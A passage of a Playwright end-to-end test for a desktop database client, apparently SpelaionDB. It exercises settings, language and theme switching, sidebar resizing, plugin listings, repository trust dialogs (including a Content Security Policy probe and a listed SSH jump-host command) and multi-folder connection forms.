    await page.waitForFunction((expected) => document.querySelectorAll(".history-entry").length === expected && document.querySelector(".history-entries")?.getAttribute("aria-busy") === "false", count);
  }
  /** Waits until the history panel shows exactly the entries `select <n> as <marker>;` for the
   *  numbers from `first` down to `last`, and returns their statements, read in the same frame.
   *  A count alone is not enough: when the search applies, one frame still shows the previous
   *  page's 50 entries as not busy, and they are cleared right after. */
  async function waitForHistoryPage(marker, first, last) {
    const handle = await page.waitForFunction(({ marker, first, last }) => {
      if (document.querySelector(".history-entries")?.getAttribute("aria-busy") !== "false") return false;
      const statements = [...document.querySelectorAll(".history-entry .history-sql")].map((sql) => sql.textContent);
      if (statements.length !== first - last + 1) return false;
      const pattern = new RegExp(`^select (\\d+) as ${marker};?$`);
      const numbers = new Set(statements.map((sql) => Number(pattern.exec(sql.trim())?.[1] ?? NaN)));
      for (let n = last; n <= first; n++) if (!numbers.has(n)) return false;
      return statements;
    }, { marker, first, last });
    return handle.jsonValue();
  }
  // The active tab when its name is exactly `name`: "orders" must not match a big_orders tab an
  // earlier step left open (a table data tab is named after its table).
  const activeTabNamed = (name) =>
    page.locator(".tabbar .tab.active").filter({ has: page.locator(".tab-label").getByText(name, { exact: true }) });
  // A connection's actions are all in its row's context menu (SDB-102).
  async function connectionMenu(connection) {
    await page.locator(`.connection-row:has-text("${connection}")`).click({ button: "right" });
    const menu = page.locator(".connection-menu");
    await menu.waitFor();
    return menu;
  }
  // Whether a connection's queries are recorded, as the local store says (never its file).
  async function historySaving(connection) {
    return page.evaluate(async (name) => {
      const connections = await window.__TAURI_INTERNALS__.invoke("list_connections");
      return connections.find((item) => item.name === name).historyEnabled;
    }, connection);
  }
  // The history preference is one of the connection's options, in its form (SDB-102).
  async function setHistorySaving(connection, enabled, screenshot) {
    await (await connectionMenu(connection)).getByRole("menuitem", { name: "Edit…" }).click();
    const form = page.locator(".modal.wizard");
    await form.getByRole("tab", { name: "Options" }).click();
    const checkbox = form.getByRole("checkbox", { name: "Save query history", exact: true });
    await checkbox.scrollIntoViewIfNeeded();
    if (await checkbox.isChecked() !== enabled) await checkbox.click();
    if (screenshot) await shot(screenshot);
    await form.getByRole("button", { name: "Save changes" }).click();
    await form.waitFor({ state: "detached" });
    assert.equal(await historySaving(connection), enabled);
  }
  // Opens a settings category in the settings dialog, runs `action` and closes the dialog:
  // the tabs behind it are left as they were.
  const CATEGORY = { appearance: 1, language: 2, explorer: 3, connections: 4, types: 5, masking: 6, history: 7, network: 8, plugins: 10, scripts: 11, editor: 12, snippets: 13, map: 14, shortcuts: 15, transfer: 16, logs: 17 };
  async function withSettings(category, action) {
    await page.locator(".activity-bar .settings-button").click();
    const dialog = page.locator(".settings-dialog");
    await dialog.waitFor();
    await dialog.locator(`.settings-nav button:nth-child(${CATEGORY[category]})`).click();
    await action(dialog.locator(".settings"));
    await dialog.locator(".wizard-header button").click();
    await dialog.waitFor({ state: "detached" });
  }
  async function setLanguage(value) {
    await withSettings("language", async (settings) => {
      await settings.locator(`input[name="language"][value="${value}"]`).click();
      await page.waitForFunction((expected) => {
        const input = document.querySelector(`input[name="language"][value="${expected}"]`);
        return input?.checked && !input.matches(":disabled") && document.documentElement.lang === expected;
      }, value);
    });
  }
  async function setTheme(value, expected) {
    await withSettings("appearance", async (settings) => {
      await settings.locator(`input[name="theme"][value="${value}"]`).click();
      await page.waitForFunction(([v, theme]) => {
        const input = document.querySelector(`input[name="theme"][value="${v}"]`);
        return input?.checked && !input.matches(":disabled") && document.documentElement.dataset.theme === theme;
      }, [value, expected]);
    });
  }
  // A plain object panel (ADR-100, point 2: the ER diagram, a notebook, the process monitor):
  // a --line border at --radius-panel and no shadow, the object bar first (the connection's logo
  // and name), its children rows divided by a line, never boxes or banners; `last` is the class
  // of the part that fills the rest.
  async function assertPlainObjectPanel(scope, { connection, last }) {
    const look = await scope.locator(".object-panel").first().evaluate((el) => {
      const style = getComputedStyle(el);
      const probe = document.createElement("span");
      probe.style.borderColor = getComputedStyle(document.documentElement).getPropertyValue("--line").trim();
      document.body.append(probe);
      const line = getComputedStyle(probe).borderTopColor;
      probe.remove();
      const bar = el.querySelector(":scope > .object-bar");
      return {
        plain: el.classList.contains("object-panel-plain"),
        first: el.firstElementChild?.classList[0] ?? null,
        children: [...el.children].map((child) => child.classList[0] ?? child.tagName.toLowerCase()),
        shadow: style.boxShadow,
        radius: style.borderTopLeftRadius,
        border: style.borderTopColor,
        line,
        logo: !!bar?.querySelector(".object-source .engine-icon"),
        connection: bar?.querySelector(".object-connection")?.textContent ?? bar?.querySelector(".object-source select option:checked")?.textContent ?? "",
        banners: el.querySelectorAll(":scope > .banner").length,
      };
    });
    assert.ok(look.plain, JSON.stringify(look));
    assert.equal(look.first, "object-bar", JSON.stringify(look));
    assert.equal(look.children.at(-1), last, JSON.stringify(look));
    assert.equal(look.shadow, "none", "a plain object panel casts no shadow");
    assert.equal(look.radius, "8px", "--radius-panel");
    assert.equal(look.border, look.line, "the plain panel's border is --line");
    assert.ok(look.logo && look.connection.includes(connection), JSON.stringify(look));
    assert.equal(look.banners, 0, JSON.stringify(look));
  }
  async function savedLanguage() {
    let value = null;
    await withSettings("language", async (settings) => {
      await settings.locator('input[name="language"]:checked:not(:disabled)').waitFor();
      value = await settings.locator('input[name="language"]:checked').getAttribute("value");
    });
    return value;
  }

  step("startup and untrusted repository", { setup: true });
  await page.locator(".activity-bar .settings-button").waitFor();
  {
    // The policy is in force (SDB-127): an inline script added to the page does not run. Its
    // refusal is the probe's, not a failure.
    const before = cspViolations.length;
    const ran = await page.evaluate(async () => {
      const script = document.createElement("script");
      script.textContent = "window.__cspProbe = true;";
      document.head.append(script);
      script.remove();
      await new Promise((done) => setTimeout(done, 200));
      return window.__cspProbe === true;
    });
    assert.equal(ran, false, "an inline script is refused by the Content Security Policy");
    for (let i = 0; i < 20 && cspViolations.length === before; i++) await page.waitForTimeout(100);
    assert.ok(cspViolations.length > before, "the refusal is reported, so the smoke would see a real one");
    cspViolations.splice(before);
  }
  // The broken local store was moved aside, never deleted, and the app opened with a new one.
  const movedStores = readdirSync(join(userDir, "db")).filter((name) => /^state\.db\.broken-\d{4}-\d{2}-\d{2}$/.test(name));
  assert.equal(movedStores.length, 1, `the broken store is kept beside the new one: ${readdirSync(join(userDir, "db"))}`);
  assert.ok(existsSync(join(userDir, "db", "state.db")), "a new local store was created");
  const startupLog = readFileSync(join(userDir, "logs", "spelaion.log"), "utf8");
  assert.match(startupLog, /could not open the local store .*state\.db: could not update the local database to schema 11: .*cancelled/);
  assert.match(startupLog, /answered by SPELAION_E2E_STARTUP_CHOICE: Start with a new local store/);
  assert.match(startupLog, /moved the local store to .*state\.db\.broken-/);
  assert.equal(await page.locator(".language-setting").count(), 0, "the language selector left the tab bar");
  assert.equal(await savedLanguage(), "system");
  await page.evaluate(() => {
    Object.defineProperty(navigator, "languages", { configurable: true, value: ["es-ES"] });
    window.dispatchEvent(new Event("languagechange"));
  });
  await page.waitForFunction(() => document.documentElement.lang === "es-ES");
  await page.evaluate(() => {
    Object.defineProperty(navigator, "languages", { configurable: true, value: ["fr-FR"] });
    window.dispatchEvent(new Event("languagechange"));
  });
  await page.waitForFunction(() => document.documentElement.lang === "en");
  await setLanguage("es");
  await page.getByText("Selecciona una conexión a la izquierda o abre una consulta nueva.").waitFor();
  await page.getByRole("button", { name: "Configuración", exact: true }).waitFor();
  const spanishActivities = page.getByRole("navigation", { name: "Barra de actividades" });
  await spanishActivities.getByRole("button", { name: "Conexiones", exact: true }).waitFor();
  await spanishActivities.getByRole("button", { name: "Historial de consultas", exact: true }).waitFor();
  await setLanguage("en");
  await page.getByText("Shop (SQLite)").waitFor();
  await page.getByText("is not trusted").waitFor();
  // The welcome screen (ADR-100): a panel with New query as its one primary action, its shortcut
  // from the registry inside the button, then the other welcome commands.
  {
    const welcome = page.locator(".welcome-panel");
    await welcome.getByRole("heading", { name: "SpelaionDB" }).waitFor();
    const primary = welcome.locator(".welcome-actions button.primary");
    assert.equal(await primary.count(), 1);
    assert.equal(await primary.getAttribute("data-command"), "tab.new");
    assert.equal(await primary.getAttribute("aria-label"), "New query");
    assert.equal(await primary.locator(".welcome-button-keys").innerText(), "Ctrl+T");
    assert.deepEqual(await welcome.locator(".welcome-actions button").evaluateAll((buttons) => buttons.map((b) => b.dataset.command)), ["tab.new", "connection.add", "file.open"]);
    await welcome.locator(".welcome-keys", { hasText: "Ctrl+Shift+P all commands" }).waitFor();
  }
  await shot("01-start");

  step("open object without a connection keeps focus and closes with Escape");
  await page.keyboard.press("Control+Shift+D");
  const emptyOpenObject = page.getByRole("dialog", { name: "Open object by name" });
  await emptyOpenObject.getByText("Connect a connection in the explorer first: the search reads its catalog.").waitFor();
  const closeEmptyOpenObject = emptyOpenObject.getByRole("button", { name: "Close", exact: true });
  const closeEmptyOpenObjectFrame = emptyOpenObject.getByRole("button", { name: "Close dialog" });
  await page.waitForFunction(() => document.activeElement?.textContent === "Close" && document.activeElement.closest('.open-object-dialog'));
  await page.keyboard.press("Tab");
  assert.equal(await closeEmptyOpenObjectFrame.evaluate((button) => document.activeElement === button), true);
  await page.keyboard.press("Tab");
  assert.equal(await closeEmptyOpenObject.evaluate((button) => document.activeElement === button), true);
  await page.keyboard.press("Shift+Tab");
  assert.equal(await closeEmptyOpenObjectFrame.evaluate((button) => document.activeElement === button), true);
  await page.keyboard.press("Escape");
  await emptyOpenObject.waitFor({ state: "detached" });
  await page.keyboard.press("Control+Shift+D");
  await emptyOpenObject.waitFor();
  await closeEmptyOpenObject.click();
  await emptyOpenObject.waitFor({ state: "detached" });

  step("Kubernetes editor requires repository trust before listing");
  await (await connectionMenu("Shop (SQLite)")).getByRole("menuitem", { name: "Edit…" }).click();
  let trustDialog = page.getByRole("dialog", { name: "Trust this repository?" });
  await trustDialog.waitFor();
  await trustDialog.getByRole("button", { name: "Don't trust" }).click();
  await page.locator(".modal.wizard").waitFor({ state: "detached" });
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  const untrustedWizard = page.locator(".modal.wizard");
  await untrustedWizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  await untrustedWizard.getByRole("tab", { name: "Kubernetes" }).click();
  const kubeCheckbox = untrustedWizard.getByRole("checkbox", { name: "Connect through kubectl port-forward" });
  await kubeCheckbox.click();
  trustDialog = page.getByRole("dialog", { name: "Trust this repository?" });
  await trustDialog.waitFor();
  await trustDialog.getByRole("button", { name: "Don't trust" }).click();
  assert.equal(await kubeCheckbox.isChecked(), false);
  await untrustedWizard.getByRole("button", { name: "Cancel" }).click();
  await untrustedWizard.waitFor({ state: "detached" });

  step("PostgreSQL form: the other databases a connection opens (SDB-491)");
  await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
  const databasesWizard = page.locator(".modal.wizard");
  await databasesWizard.locator(".engine-card", { hasText: "PostgreSQL" }).click();
  await databasesWizard.getByLabel("Database", { exact: true }).fill("app");
  const otherDatabases = databasesWizard.getByRole("radiogroup", { name: "Databases" });
  const pgOwnOnly = otherDatabases.getByRole("radio", { name: "Only app" });
  const pgNamed = otherDatabases.getByRole("radio", { name: "These databases too" });
  const pgAll = otherDatabases.getByRole("radio", { name: "Every database of the server" });
  assert.ok(await pgOwnOnly.isChecked(), "a new PostgreSQL connection opens only its own database");
  const otherList = databasesWizard.getByLabel("Other databases it opens");
  assert.equal(await otherList.count(), 0);
  await pgNamed.check();
  await otherList.fill("billing\nreports");
  await shot("sdb-491-other-databases");
  await pgAll.check();
  assert.equal(await otherList.count(), 0, "all databases need no list");
  // Behind a pooler only its own database opens: the choice is off, and says why.
  await databasesWizard.getByLabel("Pooler", { exact: true }).selectOption("session");
  assert.ok(await pgOwnOnly.isDisabled() && await pgAll.isDisabled());
  await databasesWizard.getByText(/A connection through a pooler opens only its own database/).waitFor();
  await databasesWizard.getByLabel("Pooler", { exact: true }).selectOption("");
  await databasesWizard.getByRole("button", { name: "Cancel" }).click();
  await databasesWizard.waitFor({ state: "detached" });

  step("connections sidebar: drag, keyboard resizing, limits and reset");
  const sidebar = page.locator(".sidebar");
  const activities = page.getByRole("navigation", { name: "Activity bar" });
  assert.deepEqual(await activities.getByRole("button").evaluateAll((buttons) => buttons.map((button) => button.getAttribute("aria-label"))), ["Connections", "Processes", "Search", "Query history", "Saved queries", "Tasks", "MCP server", "Settings"]);
  for (const button of await activities.getByRole("button").all()) assert.ok(await button.getAttribute("title"));
  const connectionsActivity = activities.getByRole("button", { name: "Connections" });
  assert.equal(await connectionsActivity.getAttribute("aria-pressed"), "true");
  await connectionsActivity.click();
  await sidebar.waitFor({ state: "hidden" });
  assert.equal(await connectionsActivity.getAttribute("aria-pressed"), "false");
  await connectionsActivity.click();
  await sidebar.waitFor({ state: "visible" });
  assert.equal(await connectionsActivity.getAttribute("aria-pressed"), "true");
  const sidebarResizer = page.getByRole("separator", { name: "Resize the connections panel" });
  const sidebarBox = await sidebar.boundingBox();
  const handleBox = await sidebarResizer.boundingBox();
  const mainBox = await page.locator(".main").boundingBox();
  assert.equal(Math.round(sidebarBox.width), 290);
  assert.equal(Math.round(sidebarBox.x + sidebarBox.width), Math.round(mainBox.x));
  assert.equal(Math.round(handleBox.x), Math.round(mainBox.x));
  assert.equal(Math.round(handleBox.width), 6);
  await page.mouse.move(handleBox.x + handleBox.width / 2, handleBox.y + 100);
  await page.mouse.down();
  await page.mouse.move(handleBox.x + handleBox.width / 2 + 120, handleBox.y + 100, { steps: 5 });
  await page.mouse.up();
  assert.equal(Math.round((await sidebar.boundingBox()).width), 410);
  assert.equal(await sidebarResizer.getAttribute("aria-valuenow"), "410");
  await connectionsActivity.click();
  await sidebar.waitFor({ state: "hidden" });
  await connectionsActivity.click();
  await sidebar.waitFor({ state: "visible" });
  assert.equal(Math.round((await sidebar.boundingBox()).width), 410);
  await sidebarResizer.focus();
  await page.keyboard.press("ArrowLeft");
  assert.equal(Math.round((await sidebar.boundingBox()).width), 400);
  await page.keyboard.press("Home");
  assert.equal(Math.round((await sidebar.boundingBox()).width), 210);
  await page.keyboard.press("End");
  assert.equal(Math.round((await sidebar.boundingBox()).width), Number(await sidebarResizer.getAttribute("aria-valuemax")));
  assert.ok((await page.locator(".main").boundingBox()).width >= 360);
  await sidebarResizer.dblclick();
  assert.equal(Math.round((await sidebar.boundingBox()).width), 290);

  step("side panel: its own button hides it, Ctrl+B brings the same panel back at its width (SDB-451)");
  {
    const hideButton = sidebar.getByRole("button", { name: "Hide side panel", exact: true });
    assert.equal(await hideButton.getAttribute("title"), "Hide side panel (Ctrl+B)");
    // From inside the panel: the focus goes to its icon in the activity bar.
    await hideButton.focus();
    await page.keyboard.press("Enter");
    await sidebar.waitFor({ state: "hidden" });
    assert.equal(await connectionsActivity.evaluate((button) => button === document.activeElement), true, "the focus is on the panel's activity icon");
    assert.equal(await connectionsActivity.getAttribute("aria-pressed"), "false");
    assert.equal(await sidebarResizer.isVisible(), false, "the separator is not reachable while hidden");
    await shot("sdb-451-side-panel-hidden");
    await page.keyboard.press("Control+b");
    await sidebar.waitFor({ state: "visible" });
    await page.locator(".connection-row").first().waitFor();
    assert.equal(Math.round((await sidebar.boundingBox()).width), 290);
  }

  step("settings: a dialog over the tabs, Ctrl+, opens it and Escape closes it");
  const tabsWithoutSettings = await page.locator(".tabbar [role=tab]").count();
  await page.keyboard.press("Control+,");
  const settingsDialog = page.getByRole("dialog", { name: "Settings" });
  await settingsDialog.getByRole("heading", { name: "Appearance" }).waitFor();
  for (let i = 0; i < 20; i++) {
    await page.keyboard.press("Tab");
    assert.ok(await settingsDialog.evaluate((dialog) => dialog.contains(document.activeElement)), "Tab stays in the modal");
  }
  assert.equal(await page.locator(".tabbar [role=tab]").count(), tabsWithoutSettings, "no settings tab");
  assert.equal(await page.locator(".activity-bar .settings-button").getAttribute("aria-pressed"), "true");
  // Updates (ADR-021): switched off for this run (SPELAION_NO_UPDATES), so it says so and
  // asks nothing.
  await settingsDialog.getByRole("button", { name: "Updates", exact: true }).click();
  await settingsDialog.getByRole("heading", { name: "Updates" }).waitFor();
  await settingsDialog.getByText(/^Version \d+\.\d+\.\d+$/).waitFor();
  await settingsDialog.getByRole("status").filter({ hasText: "not available in this build" }).waitFor();
  assert.equal(await page.locator(".update-notice").count(), 0, "no update notice");
  // Plugins (ADR-055): the engines' plugins came inside the installer (next to the app);
  // with SPELAION_NO_UPDATES the catalogue is not read, and the page says so.
  await settingsDialog.getByRole("button", { name: "Plugins", exact: true }).click();
  await settingsDialog.getByRole("heading", { name: "Plugins", exact: true }).waitFor();
  const pluginList = settingsDialog.getByRole("list", { name: "Plugins", exact: true });
  for (const [plugin, engines] of [
    ["spelaiondb-plugin-sqlserver", "SQL Server"],
    ["spelaiondb-plugin-mysql", "MariaDB, MySQL"],
    ["spelaiondb-plugin-postgres", "PostgreSQL"],
    ["spelaiondb-plugin-duckdb", "DuckDB"],
    ["spelaiondb-plugin-mongodb", "MongoDB"],
    ["spelaiondb-plugin-clickhouse", "ClickHouse"],
    ["spelaiondb-plugin-redis", "Redis"],
    ["spelaiondb-plugin-trino", "Presto, Trino"],
    ["spelaiondb-plugin-oracle", "Oracle"],
    ["spelaiondb-plugin-libsql", "libSQL / Turso"],
    ["spelaiondb-plugin-cassandra", "Cassandra"],
    ["spelaiondb-plugin-flightsql", "Dremio, Arrow Flight SQL, GizmoSQL"],
    ["spelaiondb-plugin-neo4j", "Neo4j"],
    ["spelaiondb-plugin-databend", "Databend"],
    ["spelaiondb-plugin-spanner", "Google Cloud Spanner"],
    ["spelaiondb-plugin-hive", "Apache Hive, Apache Impala, Apache Kyuubi, Spark SQL (Thrift server)"],
    ["spelaiondb-plugin-jdbc", "H2 (through JDBC), HSQLDB (through JDBC)"],
    ["spelaiondb-plugin-firestore", "Firestore"],
    ["spelaiondb-plugin-couchdb", "CouchDB"],
    ["spelaiondb-plugin-surrealdb", "SurrealDB"],
  ]) {
    const row = pluginList.locator(`[data-plugin="${plugin}"]`);
    await row.getByText(engines, { exact: true }).waitFor();
    await row.getByText(/^Version \d+\.\d+\.\d+, inside the installer$/).waitFor();
    assert.equal(await row.getByRole("button").count(), 0, `${plugin}: nothing to install, update or remove`);
  }
  await settingsDialog.getByRole("status").filter({ hasText: "the plugin catalogue is not read" }).waitFor();
  await shot("01c-settings-plugins");
  await page.keyboard.press("Escape");
  await settingsDialog.waitFor({ state: "detached" });
  await page.locator(".activity-bar .settings-button").click();
  await settingsDialog.getByRole("button", { name: "History", exact: true }).click();
  await settingsDialog.getByRole("button", { name: "Open query history" }).click();
  await settingsDialog.waitFor({ state: "detached" });
  await page.getByRole("complementary", { name: "Query history", exact: true }).waitFor();
  await page.getByRole("button", { name: "Close query history" }).click();
  const systemTheme = await page.evaluate(() => (matchMedia("(prefers-color-scheme: dark)").matches ? "dark" : "light"));
  assert.equal(await page.locator("html").getAttribute("data-theme"), systemTheme);
  await setTheme("dark", "dark");
  await withSettings("appearance", async () => {
    await shot("01a-settings-dark");
  });
  await setTheme("light", "light");

  // The active tab's panel, as newQuery returns it: set here too, so a step run alone without
  // the one before it (e2e/steps.mjs) still has it.
  let panel = page.locator(".tab-panel:not([hidden])");
  step("trust the repository", { setup: true });
  await page.getByRole("button", { name: "Review and trust" }).click();
  await page.getByRole("dialog").getByText("Trust this repository?").waitFor();
  {
    // The dialog lists what the repository's files can start before Trust (ADR-076, point 7):
    // the demo's start nothing, and it says so once the core has read them.
    const trustDialog = page.getByRole("dialog", { name: "Trust this repository?" });
    await trustDialog.getByText("Its connection and tunnel files start no program.").waitFor();
    assert.equal(await trustDialog.getByRole("table").count(), 0, "no list when nothing starts");
    assert.equal(await trustDialog.getByRole("alert").count(), 0, "every file of the demo was read");
  }
  await shot("02-trust");
  await page.getByRole("button", { name: "Trust", exact: true }).click();
  // Trusted, the banner goes a moment later and the explorer moves up under it: what a person
  // sees before reaching for a row (a box measured with the banner still there aims at another
  // row once it goes, SDB-279).
  await page.getByRole("button", { name: "Review and trust" }).waitFor({ state: "detached" });

  step("connection search: a typo in the name, or the type, finds the connection");
  await page.keyboard.press("Control+Shift+F");
  const connectionFilter = page.getByRole("searchbox", { name: "Filter the explorer" });
  await connectionFilter.fill("shpo");
  await page.locator(".connection-row", { hasText: "Shop (SQLite)" }).waitFor();
  assert.equal(await page.locator(".connection-row").count(), 1, "only Shop matches a typo of its name");
  await shot("sdb-13-search-typo");
  // The type's name finds every connection of that type (Production: the one behind bastions).
  await connectionFilter.fill("production");
  await page.locator(".connection-row", { hasText: "Postgres behind bastions" }).waitFor();
  assert.equal(await page.locator(".connection-row").count(), 1);
  await connectionFilter.fill("");
  await page.keyboard.press("Escape");
  // The field stays in the header (ADR-099): Escape on an empty filter closes it.
  await page.locator(".explorer-filter.open").waitFor({ state: "detached" });

  step("several folders open: a group per folder with its own trust, the same id in both, the add form reading the folder it saves into, another folder's profile edited from it, closing one (SDB-502, SDB-529, SDB-659)");
  {
    // A second repository with a connection of the same id and name as the demo's Shop
    // (SQLite), never trusted: its group says so, the demo's does not (ADR-075).
    const second = join(userDir, "second-repo");
    mkdirSync(join(second, ".spelaion", "connections"), { recursive: true });
    writeFileSync(join(second, ".spelaion", "connections", "shop.toml"), readFileSync(shopFile, "utf8"));
    // A network profile and a connection type only this folder has (SDB-529).
    mkdirSync(join(second, ".spelaion", "tunnels"), { recursive: true });
    // Its first hop goes through a command, which the trust dialog lists before Trust
    // (ADR-076, point 7). The profile is only chosen in a form here, never connected.
    writeFileSync(join(second, ".spelaion", "tunnels", "second-only.toml"), 'schema_version = 1\n\n[[hops]]\nhost = "127.0.0.1"\nport = 2221\nuser = "spelaion"\nauth = ["agent"]\ncommand = "ssh -W %h:%p sdb-507.example"\n');
    writeFileSync(join(second, ".spelaion", "connection-types.toml"), 'schema_version = 1\n\n[types.second_only]\nname = "Second only"\nconfirm_execution = true\n');
    // A broken personal file: every folder loads the personal layer, but its problem is listed
    // once, above the groups, never in a folder's group (SDB-530).
    const brokenPersonal = join(userDir, "connections", "sdb-530-broken.toml");
    mkdirSync(join(userDir, "connections"), { recursive: true });
    writeFileSync(brokenPersonal, 'schema_version = 1\nengine = "sqlite"\n');
    const tabsBefore = await page.locator(".tabbar .tab").count();
    await addFolderFromMenu(second);
    const demoGroup = page.getByRole("group", { name: "Connections of demo" });
    const secondGroup = page.getByRole("group", { name: "Connections of second-repo" });
    await demoGroup.waitFor();
    await secondGroup.waitFor();
    assert.equal(await page.locator(".tabbar .tab").count(), tabsBefore, "adding a folder closes no tab");
    await page.locator(".workspace-name", { hasText: "2 folders" }).waitFor();
    await demoGroup.locator(".connection-row", { hasText: "Shop (SQLite)" }).first().waitFor();
    await secondGroup.locator(".connection-row", { hasText: "Shop (SQLite)" }).waitFor();
    await secondGroup.getByText("This repository is not trusted", { exact: false }).waitFor();
    assert.equal(await demoGroup.getByText("This repository is not trusted", { exact: false }).count(), 0);
    await page.locator(".personal-problems", { hasText: "Personal configuration: 1 file with errors" }).waitFor();
    for (const group of [demoGroup, secondGroup]) {
      assert.equal(await group.getByText("with errors", { exact: false }).count(), 0, "no folder lists the personal problem");
    }
    await shot("sdb-502-two-folders");
    // The folder menu lists both open folders, each with its Close.
    await page.getByTitle("Add or close folders").click();
    await folderMenu().getByRole("menuitem", { name: "Close second-repo", exact: true }).waitFor();
    await folderMenu().getByRole("menuitem", { name: "Close demo", exact: true }).waitFor();
    await shot("sdb-502-folder-menu");
    await page.keyboard.press("Escape");
    await folderMenu().waitFor({ state: "detached" });
    // A tab's picker names each Shop (SQLite) with its folder: the same name in two folders.
    await page.keyboard.press("Control+t");
    const options = await page.locator(".tab-panel:not([hidden])").getByRole("combobox", { name: "Connection", exact: true }).locator("option").allInnerTexts();
    assert.ok(options.some((text) => text.startsWith("Shop (SQLite) · demo")), options.join(" | "));
    assert.ok(options.some((text) => text.startsWith("Shop (SQLite) · second-repo")), options.join(" | "));
    await page.keyboard.press("Control+w");
    await page.waitForFunction((count) => document.querySelectorAll(".tabbar .tab").length === count, tabsBefore);
    // The add form reads the folder chosen in "Save in", not the shown one (SDB-529): its
    // network profiles and its types; what the newly chosen folder lacks is taken off and said.
    await secondGroup.getByRole("button", { name: "Review and trust" }).click();
    await page.getByRole("dialog").getByText("Trust this repository?").waitFor();
    {
      // The hop's command is listed with its file, its key and its text as written, before Trust.
      const trustDialog = page.getByRole("dialog", { name: "Trust this repository?" });
      await trustDialog.getByText("Its files can start this program", { exact: false }).waitFor();
      const commandRow = trustDialog.getByRole("row").filter({ hasText: "hops.0.command" });
      await commandRow.waitFor();
      const cells = await commandRow.getByRole("cell").allInnerTexts();
      assert.deepEqual(cells, [
        ".spelaion/tunnels/second-only.toml",
        "hops.0.command",
        "A shell command, as the way to the SSH server",
        "ssh -W %h:%p sdb-507.example",
      ]);
      assert.equal(await trustDialog.getByRole("row").count(), 2, "a header and the one program");
      assert.equal(await trustDialog.getByText("start no program", { exact: false }).count(), 0);
      await shot("sdb-507-trust-programs");
    }
    await page.getByRole("button", { name: "Trust", exact: true }).click();
    await secondGroup.getByText("This repository is not trusted", { exact: false }).waitFor({ state: "detached" });
    await page.getByRole("button", { name: "Add connection", exact: true }).first().click();
    const form = page.getByRole("dialog", { name: "Add connection" });
    await form.locator(".engine-card", { hasText: "PostgreSQL" }).first().click();
    const profiles = form.getByRole("combobox", { name: "Network profile", exact: true }).locator("option");
    const typeOptions = form.getByRole("combobox", { name: "Connection type", exact: true }).locator("option");
    await form.getByRole("tab", { name: "Options" }).click();
    // second-repo, opened last, is offered first.
    assert.equal(await form.getByRole("radio", { name: "second-repo", exact: true }).isChecked(), true);
    await typeOptions.filter({ hasText: "Second only" }).waitFor({ state: "attached" });
    await form.getByRole("combobox", { name: "Connection type", exact: true }).selectOption({ label: "Second only" });
    await form.getByRole("tab", { name: "SSH" }).click();
    await profiles.filter({ hasText: "second-only" }).waitFor({ state: "attached" });
    assert.equal(await profiles.filter({ hasText: "docker-bastions" }).count(), 0, "not demo's profile");
    await form.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).check();
    await form.getByRole("combobox", { name: "Network profile", exact: true }).selectOption("second-only");
    // Saved in demo instead: demo's profile, never second-repo's, and neither choice is kept.
    await form.getByRole("tab", { name: "Options" }).click();
    await form.getByRole("radio", { name: "demo", exact: true }).check();
    const dropped = form.locator('[data-dropped~="tunnel"][data-dropped~="type"]');
    await dropped.filter({ hasText: "There is no network profile second-only in demo" }).waitFor();
    await dropped.filter({ hasText: "There is no connection type Second only in demo" }).waitFor();
    assert.equal(await typeOptions.filter({ hasText: "Second only" }).count(), 0);
    assert.equal(await form.getByRole("combobox", { name: "Connection type", exact: true }).inputValue(), "", "no type now, not a label");
    await shot("sdb-529-save-in-drops");
    await form.getByRole("tab", { name: "SSH" }).click();
    await profiles.filter({ hasText: "docker-bastions" }).waitFor({ state: "attached" });
    assert.equal(await profiles.filter({ hasText: "second-only" }).count(), 0, "not second-repo's profile");
    assert.equal(await form.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).isChecked(), false);
    // A personal connection is offered every open folder's profiles, as connecting resolves
    // them, each named with its folder; one of a folder that is not shown opens in the profile
    // editor, read from that folder (SDB-659).
    await form.getByRole("tab", { name: "Options" }).click();
    await form.getByRole("radio", { name: "Personal", exact: true }).check();
    await form.getByRole("tab", { name: "SSH" }).click();
    await profiles.filter({ hasText: "second-only (second-repo)" }).waitFor({ state: "attached" });
    await profiles.filter({ hasText: "docker-bastions (demo)" }).waitFor({ state: "attached" });
    await form.getByRole("checkbox", { name: "Connect through a network profile (SSH tunnel or proxy)" }).check();
    await form.getByRole("combobox", { name: "Network profile", exact: true }).selectOption("docker-bastions");
    await form.getByRole("button", { name: "Edit profile…" }).click();
    const otherFolderProfile = page.getByRole("dialog", { name: "Edit network profile docker-bastions" });
    assert.equal(await otherFolderProfile.getByLabel("Hop 2 Host").inputValue(), "bastion2");
    await otherFolderProfile.getByRole("radio", { name: "Project: demo", exact: true }).waitFor();
    await shot("sdb-659-other-folder-profile");
    await otherFolderProfile.getByRole("button", { name: "Cancel" }).click();
    await otherFolderProfile.waitFor({ state: "detached" });
    await form.getByRole("button", { name: "Cancel", exact: true }).click();
    await form.waitFor({ state: "detached" });
    // Closing the second folder from its group: only its connections go.
    // The broken file goes, and both folders load again without it before one closes, so the
    // folder left never shows it.
    rmSync(brokenPersonal);
    await page.evaluate(() => window.__TAURI_INTERNALS__.invoke("list_connections"));
    await secondGroup.getByRole("button", { name: "Close second-repo" }).click();
    await page.waitForFunction(() => document.querySelectorAll(".folder-group").length === 0);
    assert.equal(await page.locator(".connection-row", { hasText: "Shop (SQLite)" }).count(), 1);
    assert.equal(await page.locator(".tabbar .tab").count(), tabsBefore);
    await shot("sdb-502-one-folder-again");
  }

  step("move a repository connection between folders: drag and drop, Move to folder…, still trusted");
  const shopBefore = readFileSync(shopFile, "utf8");
  const movedShop = join(demo, ".spelaion", "connections", "docker", "shop.toml");
  const nestedShop = join(demo, ".spelaion", "connections", "docker", "eu", "shop.toml");
  // Drags with real pointer events: press on the name, move past the threshold, drop on target.
  // Each move waits for the state it leads to (the row dragged, then the target marked), and
  // the pointer is aimed again at the target's settled box until the explorer marks it.
  async function dragConnection(name, target) {
    const row = page.locator(".connection-row", { hasText: name });
    // Press where the row is now: the point is checked against the page right before the press,
    // since anything above the explorer can still move it after its box settled (SDB-279).
    let from = await settledBox(row.locator(".label"));
    const pressedRow = (box) => page.evaluate(({ x, y }) => document.elementFromPoint(x, y)?.closest(".connection-row")?.textContent ?? null, { x: box.x + box.width / 2, y: box.y + box.height / 2 });
    for (let tries = 0; !(await pressedRow(from))?.includes(name); tries++) {
